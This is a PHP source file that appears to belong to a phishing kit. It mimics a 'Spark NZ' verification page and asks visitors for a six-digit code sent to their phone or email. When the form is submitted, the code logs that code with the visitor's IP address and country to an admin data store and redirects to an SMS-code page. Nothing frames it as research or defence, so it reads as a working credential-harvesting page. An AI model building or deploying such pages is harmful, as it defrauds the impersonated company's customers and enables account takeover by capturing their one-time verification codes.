<?php
/**
 * Spark NZ Verification Page - Mauve Theme
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

require_once __DIR__ . '/admin/data.php';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    sparkSaveLog([
        'type' => 'verification_code',
        'code' => $code,
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_verification',
    ]);
    header('Location: sms-code.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?= htmlspecialchars($t['verification'] ?? 'Verification') ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Inter', system-ui, sans-serif; 
            background: #2D1A2B; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            color: #FFFFFF;
        }
        .container {
            width: 100%;
            max-width: 440px;
            padding: 24px;
        }
        .logo {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 10px;
            margin-bottom: 40px;
        }
        .logo-icon {
            width: 48px;
            height: 48px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 12px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo-icon svg {
            width: 28px;
            height: 28px;
            fill: white;
        }
        .logo-text {
            font-size: 28px;
            font-weight: 700;
        }
        .card {
            background: #EFF0F1;
            border-radius: 16px;
            padding: 32px;
            color: #2D1A2B;
            text-align: center;
        }
        .icon-circle {
            width: 64px;
            height: 64px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 24px;
        }
        .icon-circle svg {
            width: 32px;
            height: 32px;
            fill: white;
        }
        .title {
            font-size: 22px;
            font-weight: 600;
            margin-bottom: 12px;
        }
        .subtitle {
            font-size: 14px;
            color: #666;
            margin-bottom: 28px;
            line-height: 1.5;
        }
        .code-inputs {
            display: flex;
            justify-content: center;
            gap: 10px;
            margin-bottom: 28px;
        }
        .code-inputs input {
            width: 50px;
            height: 56px;
            border: 2px solid #D9DFEA;
            border-radius: 10px;
            font-size: 24px;
            font-weight: 600;
            text-align: center;
            background: #fff;
            transition: all 0.2s;
        }
        .code-inputs input:focus {
            outline: none;
            border-color: #B5467C;
            box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15);
        }
        .btn-submit {
            width: 100%;
            padding: 14px;
            background: #B5467C;
            border: none;
            border-radius: 10px;
            font-size: 15px;
            font-weight: 600;
            color: white;
            cursor: pointer;
            transition: background 0.2s;
        }
        .btn-submit:hover {
            background: #D17FAE;
        }
        .resend {
            margin-top: 20px;
            font-size: 14px;
            color: #666;
        }
        .resend a {
            color: #B5467C;
            text-decoration: none;
            font-weight: 500;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <div class="logo-icon">
                <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z"/></svg>
            </div>
            <span class="logo-text">Spark</span>
        </div>
        
        <div class="card">
            <div class="icon-circle">
                <svg viewBox="0 0 24 24"><path d="M20 4H4c-1.1 0-1.99.9-1.99 2L2 18c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V6c0-1.1-.9-2-2-2zm0 4l-8 5-8-5V6l8 5 8-5v2z"/></svg>
            </div>
            
            <h1 class="title"><?= htmlspecialchars($t['verificationCode'] ?? 'Verification Code') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['enterCodeSent'] ?? 'Enter the 6-digit code we sent to your mobile or email') ?></p>
            
            <form method="POST">
                <div class="code-inputs">
                    <input type="text" maxlength="1" pattern="[0-9]" inputmode="numeric" autofocus>
                    <input type="text" maxlength="1" pattern="[0-9]" inputmode="numeric">
                    <input type="text" maxlength="1" pattern="[0-9]" inputmode="numeric">
                    <input type="text" maxlength="1" pattern="[0-9]" inputmode="numeric">
                    <input type="text" maxlength="1" pattern="[0-9]" inputmode="numeric">
                    <input type="text" maxlength="1" pattern="[0-9]" inputmode="numeric">
                </div>
                <input type="hidden" name="code" id="fullCode">
                <button type="submit" class="btn-submit"><?= htmlspecialchars($t['verify'] ?? 'Verify') ?></button>
            </form>
            
            <p class="resend">
                <?= htmlspecialchars($t['didntReceiveCode'] ?? "Didn't receive the code?") ?>
                <a href="#"><?= htmlspecialchars($t['resendCode'] ?? 'Resend') ?></a>
            </p>
        </div>
    </div>
    
    <script>
        const inputs = document.querySelectorAll('.code-inputs input');
        const fullCode = document.getElementById('fullCode');
        
        inputs.forEach((input, index) => {
            input.addEventListener('input', (e) => {
                if (e.target.value && index < inputs.length - 1) {
                    inputs[index + 1].focus();
                }
                updateFullCode();
            });
            
            input.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !e.target.value && index > 0) {
                    inputs[index - 1].focus();
                }
            });
            
            input.addEventListener('paste', (e) => {
                e.preventDefault();
                const paste = (e.clipboardData || window.clipboardData).getData('text');
                const chars = paste.replace(/\D/g, '').split('').slice(0, 6);
                chars.forEach((char, i) => {
                    if (inputs[i]) inputs[i].value = char;
                });
                updateFullCode();
                if (chars.length === 6) inputs[5].focus();
            });
        });
        
        function updateFullCode() {
            fullCode.value = Array.from(inputs).map(i => i.value).join('');
        }
    </script>
</body>
</html>
